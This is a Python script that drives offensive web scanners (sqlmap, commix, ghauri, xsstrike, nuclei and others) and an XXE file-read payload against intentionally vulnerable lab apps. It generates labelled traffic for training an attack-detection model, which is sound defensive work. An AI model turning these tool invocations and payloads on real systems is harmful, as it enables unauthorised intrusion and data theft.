#!/usr/bin/env python3
"""Attack-lab driver: run the pinned tools in ground-truth-labelled windows.

Usage (as root, on the lab, after setup): drive.py SECONDS OUT_DIR
       drive.py --dry-run    (anywhere: lists one round's tool invocations, runs nothing)

Every request the lab records goes through the host's nginx with the Shrike
capture module, exactly as in the benign lab, so the W10 ingest reads the
export unchanged. The label of each request is recorded OUTSIDE the request,
in `OUT_DIR/ground-truth.jsonl`: one line per run (one tool against one
target for one class), with the run's start and end as RFC 3339 UTC. The
events of a run are those the daemon received in that window (the event's
`time`, C7). No label marker is ever sent to nginx or the apps; the tools'
own headers still differ from the baseline's (README.md, "Known limitation:
header fingerprints"). The runs are strictly sequential with a
one-second guard gap, so the windows never overlap. Each run is bounded by
GNU `timeout -s KILL`, which kills the tool's whole process group, and every
process left in the container is killed before the run's end is written, so
no tool sends into the next window. The plan repeats in rounds until the
budget is spent; each run gets a bounded share of it.

The driver does not decide labels for the model; it records what it did. The
ground truth is:

    tool          the tool that sent the requests (pinned; manifest attack-lab
                  and attack-lab-test). Held-out tools (sqlmap, dalfox, zap,
                  nuclei-tags) run only against the held-out target, and the
                  W10 adapter keeps them out of training in any case
                  (adapters.HELD_OUT_TOOLS)
    intended_class one of the 8-class model's classes, or "benign"
    target        the application the run targeted
    host          the host name the run used (<target>.lab.test; every lab host
                  name resolves to nginx inside the tool containers)
    split_target  "train" or "test": held out by target application, so a
                  test application (Mutillidae II, sink-test) is never trained
                  on (training/data/README.md, this lab's README.md)
    kind          "attack" or "benign" (the baseline hard negatives)

The driver runs offline: nuclei uses the vendored templates and no OAST,
ffuf replays the vendored payload lists, and no tool may reach the internet
(the lab has no route to it; README.md "Containment").
"""

import http.cookiejar
import json
import os
import random
import re
import shlex
import subprocess
import sys
import time
from datetime import datetime, timezone

GW = "172.31.0.1"  # the host's nginx, the recorded entry point (compose.yaml)
TOOLS = "tools"  # compose service names resolved to container ids below
ZAP = "zap"

# Target application -> (Host header, split_target). Held out by target:
# a test target is never trained on.
TARGETS = {
    "dvwa": ("dvwa.lab.test", "train"),
    "juice": ("juice.lab.test", "train"),
    "webgoat": ("webgoat.lab.test", "train"),
    "sink": ("sink.lab.test", "train"),
    "mutillidae": ("mutillidae.lab.test", "test"),
    "sink-test": ("sink-test.lab.test", "test"),
}

# Payload lists in the tools image (labs/attack/tools/Dockerfile), per class.
PATT = "/opt/payloads/patt"
FUZZDB = "/opt/payloads/fuzzdb/attack"
LISTS = {
    "sqli": f"{PATT}/SQL Injection/Intruder/Auth_Bypass.txt",
    "xss": f"{PATT}/XSS Injection/Intruders/IntrudersXSS.txt",
    "cmdi": f"{PATT}/Command Injection/Intruder/command_exec.txt",
    "traversal": f"{FUZZDB}/path-traversal/path-traversal-windows.txt",
    "ssti": f"{PATT}/Server Side Template Injection/Intruder/ssti.fuzz",
    "ldap": f"{PATT}/LDAP Injection/Intruder/LDAP_FUZZ.txt",
    "nosql": f"{PATT}/NoSQL Injection/Intruder/NoSQL.txt",
    "redirect": f"{FUZZDB}/redirect/redirect-urls-template.txt",
}
# The sink route each payload class is replayed against (sink/app.py).
SINK_ROUTE = {"sqli": "/sqli?id=FUZZ", "xss": "/xss?q=FUZZ", "cmdi": "/cmd?host=FUZZ",
              "traversal": "/path?file=FUZZ", "ssti": "/tpl?name=FUZZ",
              "ldap": "/dir?filter=FUZZ", "nosql": "/dir?user=FUZZ", "redirect": "/fetch?url=FUZZ"}


def now():
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def container(service):
    # By compose labels, so it works with docker-compose v1 (Debian, which
    # names containers lab_<service>_1) and v2 alike.
    out = subprocess.run(
        ["docker", "ps", "-q",
         "-f", "label=com.docker.compose.project=lab",
         "-f", f"label=com.docker.compose.service={service}"],
        capture_output=True, text=True).stdout.strip()
    return out.splitlines()[0] if out else ""




def image_of(cid):
    """The image a container runs, as images.txt names it (repository:tag,
    repository digest, image id); the bare image id if it is not listed."""
    if not cid:
        return None
    iid = subprocess.run(["docker", "inspect", "-f", "{{.Image}}", cid],
                         capture_output=True, text=True).stdout.strip()
    try:
        with open("/srv/lab/images.txt", encoding="utf-8") as f:
            for line in f:
                parts = line.split()
                if len(parts) == 3 and iid.startswith("sha256:") and iid[7:].startswith(parts[2]):
                    return line.strip()
    except OSError:
        pass
    return iid


def host_of(target):
    return TARGETS[target][0]


def url(target, path):
    return f"http://{host_of(target)}{path}"


def dvwa_session():
    """Logs in to DVWA (its public default user) straight at the container,
    not through nginx, so the login is not recorded. Returns the cookie the
    tools send, with the security level set to low; "" if it fails."""
    import urllib.parse
    import urllib.request
    base = "http://172.31.0.10"  # dvwa's address on the lab bridge (compose.yaml)
    jar = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    try:
        page = op.open(f"{base}/login.php", timeout=10).read().decode(errors="replace")
        tok = re.search(r"name='user_token' value='([0-9a-f]+)'", page)
        data = urllib.parse.urlencode({"username": "admin", "password": "password",
                                       "Login": "Login", "user_token": tok.group(1) if tok else ""})
        op.open(f"{base}/login.php", data=data.encode(), timeout=10).read()
    except Exception as e:  # noqa: BLE001 - a failed login only thins DVWA's runs
        print(f"  dvwa login failed: {e}", flush=True)
        return ""
    sid = next((c.value for c in jar if c.name == "PHPSESSID"), "")
    return f"PHPSESSID={sid}; security=low" if sid else ""


# Benign values for the baseline: ordinary input to the same endpoints the
# attacks hit (hard negatives), varied so the baseline is not a few repeats.
WORDS = ("alice", "bob", "carol", "report", "invoice 2024", "hello world", "berlin", "tea",
         "laptop stand", "o'brien", "c++ tutorial", "50% off", "why is the sky blue?",
         "select a size", "drop-down menu", "<3 thanks", "path/to/notes.txt", "a & b",
         "price < 100", "1=1 is true", "example.org", "Zürich", "naïve café", "2024-12-01")


class Driver:
    # Rough number of runs in one round of plan(): bounds one run's share of
    # the budget, so a slow tool cannot starve the rest.
    EST_RUNS = 50

    def __init__(self, out_dir, budget_s):
        self.out = out_dir
        self.budget = budget_s
        self.deadline = time.monotonic() + budget_s
        self.cap = max(15, budget_s // self.EST_RUNS)
        self.gt = open(f"{out_dir}/ground-truth.jsonl", "w", encoding="utf-8")
        self.stats = []
        self.tools = container(TOOLS)
        self.zap = container(ZAP)
        self.dvwa_cookie = ""
        self.rng = random.Random(0)

    def left(self):
        return max(0, int(self.deadline - time.monotonic()))

    def run_s(self):
        """Seconds this run may take: its share of the budget, but no more
        than the budget has left."""
        return min(self.left(), self.cap)

    def leftovers(self, cid):
        """Kills every process in the container but its idle PID 1 (`sleep
        infinity`, which ignores signals from inside), and waits until
        `docker top` shows only that one. Returns the number still running
        after 10 s (0 normally)."""
        # As the container's own user (lab in the tools image, zap in ZAP's):
        # the tools run as that user, and root in the tools container has no
        # CAP_KILL (cap_drop ALL), so it could not signal them.
        subprocess.run(["docker", "exec", cid, "sh", "-c", "kill -9 -1"],
                       stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        n = -1
        for _ in range(20):
            out = subprocess.run(["docker", "top", cid, "-o", "pid"], capture_output=True, text=True).stdout
            n = max(0, len(out.strip().splitlines()) - 2)  # header and PID 1
            if n == 0:
                break
            time.sleep(0.5)
        return n

    def run(self, tool, intended_class, target, kind, argv, zap=False, tty=False):
        """One window: record start, run argv in the tool (or zap) container,
        kill whatever is left, record end."""
        if self.left() <= 0:
            return
        cid = self.zap if zap else self.tools
        if not cid:
            return
        host, split = TARGETS[target]
        limit = self.run_s()
        cmd = (["docker", "exec"] + (["-t"] if tty else [])
               + [cid, "timeout", "-s", "KILL", str(max(1, limit)), "sh", "-c", argv])
        start = now()
        rc = None
        output = ""
        try:
            p = subprocess.run(cmd, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                               stderr=subprocess.STDOUT, text=True, errors="replace",
                               timeout=limit + 20)
            rc, output = p.returncode, p.stdout
        except subprocess.TimeoutExpired as e:
            rc = "timeout"
            output = e.stdout.decode(errors="replace") if isinstance(e.stdout, bytes) else (e.stdout or "")
        left = self.leftovers(cid)
        end = now()
        # The tool's own output (its tail), to diagnose a run that sent
        # little; it stays beside the recording, never in a request.
        os.makedirs(f"{self.out}/tool-logs", exist_ok=True)
        with open(f"{self.out}/tool-logs/{len(self.stats):04d}-{tool}-{target}.log", "w",
                  encoding="utf-8") as f:
            f.write(output[-20000:])
        rec = {"tool": tool, "intended_class": intended_class, "target": target,
               "host": host, "split_target": split, "kind": kind,
               "start": start, "end": end}
        self.gt.write(json.dumps(rec, sort_keys=True) + "\n")
        self.gt.flush()
        self.stats.append({**rec, "exit": rc, "leftover_processes": left})
        print(f"  [{split:5}] {tool:9} {intended_class:12} {target:11} {start} -> {end} (exit {rc})", flush=True)
        time.sleep(1)  # guard gap: windows never overlap

    def cookie_opt(self, target, flag):
        if target == "dvwa" and self.dvwa_cookie:
            return f" {flag} {shlex.quote(self.dvwa_cookie)}"
        return ""

    # --- tool invocations (bounded, offline) --------------------------------

    def ffuf(self, cls, target, label_class):
        argv = (f"ffuf -u {shlex.quote(url(target, SINK_ROUTE[cls]))} -w {shlex.quote(LISTS[cls])} "
                f"-t 20 -rate 200 -s -timeout 5 -maxtime {self.run_s()} -mc all -o /dev/null")
        self.run("ffuf", label_class, target, "attack", argv)

    def xxe_post(self, target, n=60):
        body = "<?xml version='1.0'?><!DOCTYPE r [<!ENTITY e SYSTEM 'file:///etc/hostname'>]><r>&e;</r>"
        argv = (f"i=0; while [ $i -lt {n} ]; do curl -s -o /dev/null -m 5 -X POST "
                f"-H 'Content-Type: application/xml' --data {shlex.quote(body)} "
                f"{shlex.quote(url(target, '/xml'))}; i=$((i+1)); done")
        self.run("payload-xxe", "xxe", target, "attack", argv)

    def nuclei_dast(self, cls, target, urls):
        """nuclei's fuzzing templates for one class, against URLs with parameters."""
        lst = " ".join(shlex.quote(u) for u in urls)
        argv = (f"printf '%s\\n' {lst} > /tmp/urls-{target}.txt; "
                f"nuclei -l /tmp/urls-{target}.txt -dast -duc -ni -t /opt/nuclei-templates/dast/vulnerabilities/{DAST_DIR[cls]}/ "
                f"{NUCLEI_EXCLUDE} "
                f"-rl 150 -c 25 -timeout 5 -no-color -silent{self.cookie_opt(target, '-H').replace(' -H ', ' -H Cookie:')}")
        self.run("nuclei", cls, target, "attack", argv)

    def nuclei_tags(self, cls, target):
        """nuclei's detection templates tagged with one class, against the
        app. Their origins were never traced, so this is its own tool
        (nuclei-tags), held out: held-out targets only, never trained on."""
        assert TARGETS[target][1] == "test", "nuclei-tags runs against held-out targets only"
        argv = (f"nuclei -u {shlex.quote(url(target, '/'))} -duc -ni -tags {NUCLEI_TAGS[cls]} "
                f"-t /opt/nuclei-templates/http/ {NUCLEI_EXCLUDE} -rl 60 -c 25 -timeout 5 -no-color -silent")
        self.run("nuclei-tags", cls, target, "attack", argv)

    def sqlmap(self, target, u, data=None):
        assert TARGETS[target][1] == "test", "sqlmap (evaluation only) runs against held-out targets only"
        argv = (f"python3 /opt/tools/sqlmap/sqlmap.py -u {shlex.quote(u)}"
                + (f" --data={shlex.quote(data)}" if data else "")
                + self.cookie_opt(target, "--cookie")
                + " --batch --random-agent --level=3 --risk=2 --technique=BEUST "
                  "--disable-coloring --flush-session --fresh-queries -v0")
        self.run("sqlmap", "sqli", target, "attack", argv)

    def ghauri(self, target, u, data=None):
        argv = (f"cd /opt/tools/ghauri && python3 -W ignore -m ghauri.scripts.ghauri -u {shlex.quote(u)}"
                + (f" --data {shlex.quote(data)}" if data else "")
                + self.cookie_opt(target, "--cookie")
                + " --batch --level 3 --flush-session")
        self.run("ghauri", "sqli", target, "attack", argv)

    def commix(self, target, u, data=None):
        # commix reads its targets from stdin unless it has a terminal: tty.
        argv = (f"python3 /opt/tools/commix/commix.py -u {shlex.quote(u)}"
                + (f" --data={shlex.quote(data)}" if data else "")
                + self.cookie_opt(target, "--cookie")
                + " --batch --random-agent --level=3 --flush-session --output-dir=/tmp/commix")
        self.run("commix", "cmdi", target, "attack", argv, tty=True)

    def dalfox(self, target, u):
        # dalfox v3 CLI (Rust rewrite): `scan` subcommand. Held out.
        assert TARGETS[target][1] == "test", "dalfox (held out) runs against held-out targets only"
        argv = (f"dalfox scan {shlex.quote(u)}" + self.cookie_opt(target, "--cookies")
                + " --no-color --silence --workers 10 --timeout 5")
        self.run("dalfox", "xss", target, "attack", argv)

    def xsstrike(self, target, u):
        hdr = f" --headers {shlex.quote('Cookie: ' + self.dvwa_cookie)}" if target == "dvwa" and self.dvwa_cookie else ""
        argv = f"python3 /opt/tools/xsstrike/xsstrike.py -u {shlex.quote(u)}{hdr} --skip --timeout 5 --crawl -l 2"
        self.run("xsstrike", "xss", target, "attack", argv)

    def nikto(self, target):
        argv = (f"nikto -h {shlex.quote(url(target, '/'))} -maxtime {self.run_s()}s "
                f"-nointeractive -ask no")
        self.run("nikto", "other_attack", target, "attack", argv)

    def zap_scan(self, target):
        """ZAP's spider and active scan (its default policy covers several
        classes; labelled other_attack as a whole)."""
        assert TARGETS[target][1] == "test", "ZAP (held out) runs against held-out targets only"
        if self.run_s() < 90:
            return
        mins = max(1, self.run_s() // 60 - 1)
        argv = f"/zap/zap-full-scan.py -t {shlex.quote(url(target, '/'))} -m 1 -T {mins} -I"
        self.run("zap", "other_attack", target, "attack", argv, zap=True)

    def benign_baseline(self, target, n=60):
        """Hard negatives: ordinary requests with ordinary values, including to
        the very endpoints the attacks hit."""
        reqs = []
        for _ in range(n):
            path, method, data = self.rng.choice(BENIGN[target])
            w = self.rng.choice(WORDS)
            import urllib.parse
            q = urllib.parse.quote(w)
            reqs.append((method, path.replace("{w}", q), data.replace("{w}", q) if data else None))
        lines = []
        cookie = f" -H {shlex.quote('Cookie: ' + self.dvwa_cookie)}" if target == "dvwa" and self.dvwa_cookie else ""
        for method, path, data in reqs:
            d = f" --data {shlex.quote(data)}" if data else ""
            lines.append(f"curl -s -o /dev/null -m 5 -X {method}{cookie}{d} "
                         f"-A 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' "
                         f"{shlex.quote(url(target, path))}")
        self.run("baseline", "benign", target, "benign", "; ".join(lines))

    def close(self):
        self.gt.close()
        with open(f"{self.out}/driver-stats.json", "w", encoding="utf-8") as f:
            json.dump({"budget_s": self.budget, "runs": self.stats,
                       "images": {svc: image_of(cid) for svc, cid in ((TOOLS, self.tools), (ZAP, self.zap))},
                       "dvwa_session": self.dvwa_cookie != ""}, f, indent=2)


# nuclei: fuzzing template directory and detection tags per class. The two
# templates derived from held-out tools are never run (decision 0006 rule 7):
# reflection-ssti.yaml (ZAP's SstiScanRule) and time-based-sqli.yaml (strings
# sqlmap generated).
NUCLEI_EXCLUDE = ("-et /opt/nuclei-templates/dast/vulnerabilities/sqli/time-based-sqli.yaml "
                  "-et /opt/nuclei-templates/dast/vulnerabilities/ssti/reflection-ssti.yaml")
DAST_DIR = {"sqli": "sqli", "xss": "xss", "cmdi": "cmdi", "traversal": "lfi", "ssti": "ssti", "xxe": "xxe"}
NUCLEI_TAGS = {"sqli": "sqli", "xss": "xss", "cmdi": "rce,cmdi", "traversal": "lfi,traversal",
               "ssti": "ssti", "xxe": "xxe", "other_attack": "ssrf,redirect,injection,ldap,nosqli"}

# URLs with an obvious injection point on each real app (the request is what
# matters, not whether the app is exploitable).
DVWA = {
    "sqli": url("dvwa", "/vulnerabilities/sqli/?id=1&Submit=Submit"),
    "xss": url("dvwa", "/vulnerabilities/xss_r/?name=alice"),
    "fi": url("dvwa", "/vulnerabilities/fi/?page=include.php"),
    "exec": url("dvwa", "/vulnerabilities/exec/"),
}
MUT = {
    "sqli": url("mutillidae", "/index.php?page=user-info.php&username=bob&password=x&user-info-php-submit-button=View+Account+Details"),
    "xss": url("mutillidae", "/index.php?page=dns-lookup.php&target_host=example.org&dns-lookup-php-submit-button=Lookup+DNS"),
    "fi": url("mutillidae", "/index.php?page=text-file-viewer.php&textfile=http%3A%2F%2Fwww.textfiles.com%2Fhacking%2Fauditool.txt&text-file-viewer-php-submit-button=View+File"),
    "exec": url("mutillidae", "/index.php?page=dns-lookup.php"),
}
JUICE_SEARCH = url("juice", "/rest/products/search?q=apple")
WEBGOAT_LOGIN = url("webgoat", "/WebGoat/login")

# commix on the training targets: (target, URL, form body or None), every
# parameter one that already takes shell-like input (a host name or a
# command). DVWA's exec page finds the injection at once, so commix stops
# after a few requests there (23 distinct ones in run 20261211T115127Z,
# against 1,781 on Mutillidae); the training sink executes nothing, so
# commix goes through its whole payload set on the sink's /cmd route, in
# the query and in a form body. The seed value (`lab-host.example`) is one the benign baseline never sends, so
# commix's first, unmodified request never shares a dedup key with a baseline request. Juice Shop and WebGoat have no parameter
# that takes shell-like input. Never a test target (Mutillidae, sink-test):
# a test checks it.
COMMIX_TRAIN = (
    ("dvwa", DVWA["exec"], "ip=127.0.0.1&Submit=Submit"),
    ("sink", url("sink", "/cmd?host=lab-host.example"), None),
    ("sink", url("sink", "/cmd?cmd=uptime"), None),
    ("sink", url("sink", "/cmd"), "host=lab-host.example"),
)

# Benign request templates per target: (path, method, form body); {w} is an
# ordinary word or phrase.
BENIGN = {
    "dvwa": [("/index.php", "GET", None), ("/instructions.php", "GET", None), ("/about.php", "GET", None),
             ("/vulnerabilities/sqli/?id=3&Submit=Submit", "GET", None),
             ("/vulnerabilities/xss_r/?name={w}", "GET", None),
             ("/vulnerabilities/fi/?page=file1.php", "GET", None),
             ("/vulnerabilities/exec/", "POST", "ip=127.0.0.1&Submit=Submit"),
             ("/vulnerabilities/xss_s/", "POST", "txtName={w}&mtxMessage={w}&btnSign=Sign+Guestbook")],
    "juice": [("/", "GET", None), ("/rest/products/search?q={w}", "GET", None), ("/api/Products", "GET", None),
              ("/rest/languages", "GET", None), ("/api/Challenges/?name=Score%20Board", "GET", None),
              ("/rest/admin/application-version", "GET", None), ("/api/Quantitys/", "GET", None)],
    "webgoat": [("/WebGoat/login", "GET", None), ("/WebGoat/registration", "GET", None),
                ("/WebGoat/login", "POST", "username={w}&password={w}"), ("/WebGoat/css/main.css", "GET", None)],
    "mutillidae": [("/index.php?page=home.php", "GET", None),
                   ("/index.php?page=user-info.php&username={w}&password={w}&user-info-php-submit-button=View+Account+Details", "GET", None),
                   ("/index.php?page=dns-lookup.php", "POST", "target_host=example.org&dns-lookup-php-submit-button=Lookup+DNS"),
                   ("/index.php?page=add-to-your-blog.php", "GET", None), ("/index.php?page=login.php", "GET", None),
                   ("/index.php?page=text-file-viewer.php", "GET", None)],
    "sink": [("/sqli?id={w}", "GET", None), ("/xss?q={w}", "GET", None), ("/cmd?host=example.org", "GET", None),
             ("/path?file={w}", "GET", None), ("/tpl?name={w}", "GET", None), ("/dir?user={w}", "GET", None),
             ("/fetch?url=https%3A%2F%2Fexample.org%2F", "GET", None)],
}
BENIGN["sink-test"] = BENIGN["sink"]


def one_round(d):
    """One round of sequential runs. Train targets feed attack-lab; the
    held-out targets (mutillidae, sink-test) feed attack-lab-test (held out by
    target application, and the held-out tools by tool as well)."""
    d.dvwa_cookie = dvwa_session() or d.dvwa_cookie

    # Payload replay on the sink covers every class (train and held out).
    for t in ("sink", "sink-test"):
        for cls in ("sqli", "xss", "cmdi", "traversal", "ssti"):
            d.ffuf(cls, t, cls)
        for cls in ("ldap", "nosql", "redirect"):  # fold into other_attack (spec 9.2)
            d.ffuf(cls, t, "other_attack")
        d.xxe_post(t)

    # Training apps: training tools only. The held-out tools (sqlmap, which
    # is evaluation only by its authors' reading of its licence; dalfox; ZAP;
    # nuclei's unreviewed tag runs) run only against the held-out target
    # below (manifest attack-lab-test, decision 0006 rules 4 and 7).
    d.ghauri("dvwa", DVWA["sqli"])
    d.ghauri("webgoat", WEBGOAT_LOGIN, data="username=alice&password=secret")
    for target, u, data in COMMIX_TRAIN:
        d.commix(target, u, data=data)
    d.xsstrike("dvwa", DVWA["xss"])
    d.xsstrike("juice", JUICE_SEARCH)
    for cls, urls in (("sqli", [DVWA["sqli"]]), ("xss", [DVWA["xss"]]), ("traversal", [DVWA["fi"]]),
                      ("cmdi", [DVWA["sqli"], DVWA["xss"]]), ("ssti", [DVWA["xss"]])):
        d.nuclei_dast(cls, "dvwa", urls)
    for cls in ("sqli", "xss", "ssti", "traversal"):
        d.nuclei_dast(cls, "juice", [JUICE_SEARCH])
    d.nikto("juice")
    d.nikto("webgoat")

    # The held-out target (Mutillidae II): the training tools, plus the
    # held-out ones.
    d.sqlmap("mutillidae", MUT["sqli"])
    d.ghauri("mutillidae", MUT["sqli"])
    d.commix("mutillidae", MUT["exec"], data="target_host=example.org&dns-lookup-php-submit-button=Lookup+DNS")
    d.dalfox("mutillidae", MUT["xss"])
    d.xsstrike("mutillidae", MUT["xss"])
    for cls, urls in (("sqli", [MUT["sqli"]]), ("xss", [MUT["xss"]]), ("traversal", [MUT["fi"]]),
                      ("cmdi", [MUT["xss"]]), ("ssti", [MUT["sqli"]])):
        d.nuclei_dast(cls, "mutillidae", urls)
    for cls in ("sqli", "xss", "traversal", "cmdi", "ssti", "xxe", "other_attack"):
        d.nuclei_tags(cls, "mutillidae")
    d.nikto("mutillidae")
    d.zap_scan("mutillidae")

    # Benign baseline (hard negatives) against every target.
    for t in TARGETS:
        d.benign_baseline(t)


class DryRun:
    """Records the tool invocations of one round instead of running them (`drive.py --dry-run`)."""

    def __init__(self):
        self.calls = []
        self.dvwa_cookie = ""

    def __getattr__(self, tool):
        return lambda *args, **kw: self.calls.append((tool, args, kw))


def dry_run():
    """The invocations of one round, as (tool, args, kwargs), without the lab: no DVWA login, nothing sent."""
    global dvwa_session
    login, dvwa_session = dvwa_session, lambda: ""
    try:
        d = DryRun()
        one_round(d)
    finally:
        dvwa_session = login
    return d.calls


def main():
    if sys.argv[1:] == ["--dry-run"]:
        for tool, args, kw in dry_run():
            print(tool, " ".join(map(str, args)), " ".join(f"{k}={v}" for k, v in kw.items()))
        return
    if len(sys.argv) != 3:
        sys.exit("usage: drive.py SECONDS OUT_DIR | drive.py --dry-run")
    budget = int(sys.argv[1])
    out = sys.argv[2]
    d = Driver(out, budget)
    if not d.tools:
        sys.exit("drive: the tools container is not running")
    print(f"== drive: {budget} s budget, {d.cap} s per run, tools={d.tools[:12]} zap={'yes' if d.zap else 'no'}", flush=True)
    rounds = 0
    try:
        while d.left() > 0:
            rounds += 1
            print(f"== drive: round {rounds}", flush=True)
            one_round(d)
    finally:
        d.close()
    print(f"== drive: done ({rounds} rounds, {len(d.stats)} runs)", flush=True)


if __name__ == "__main__":
    main()
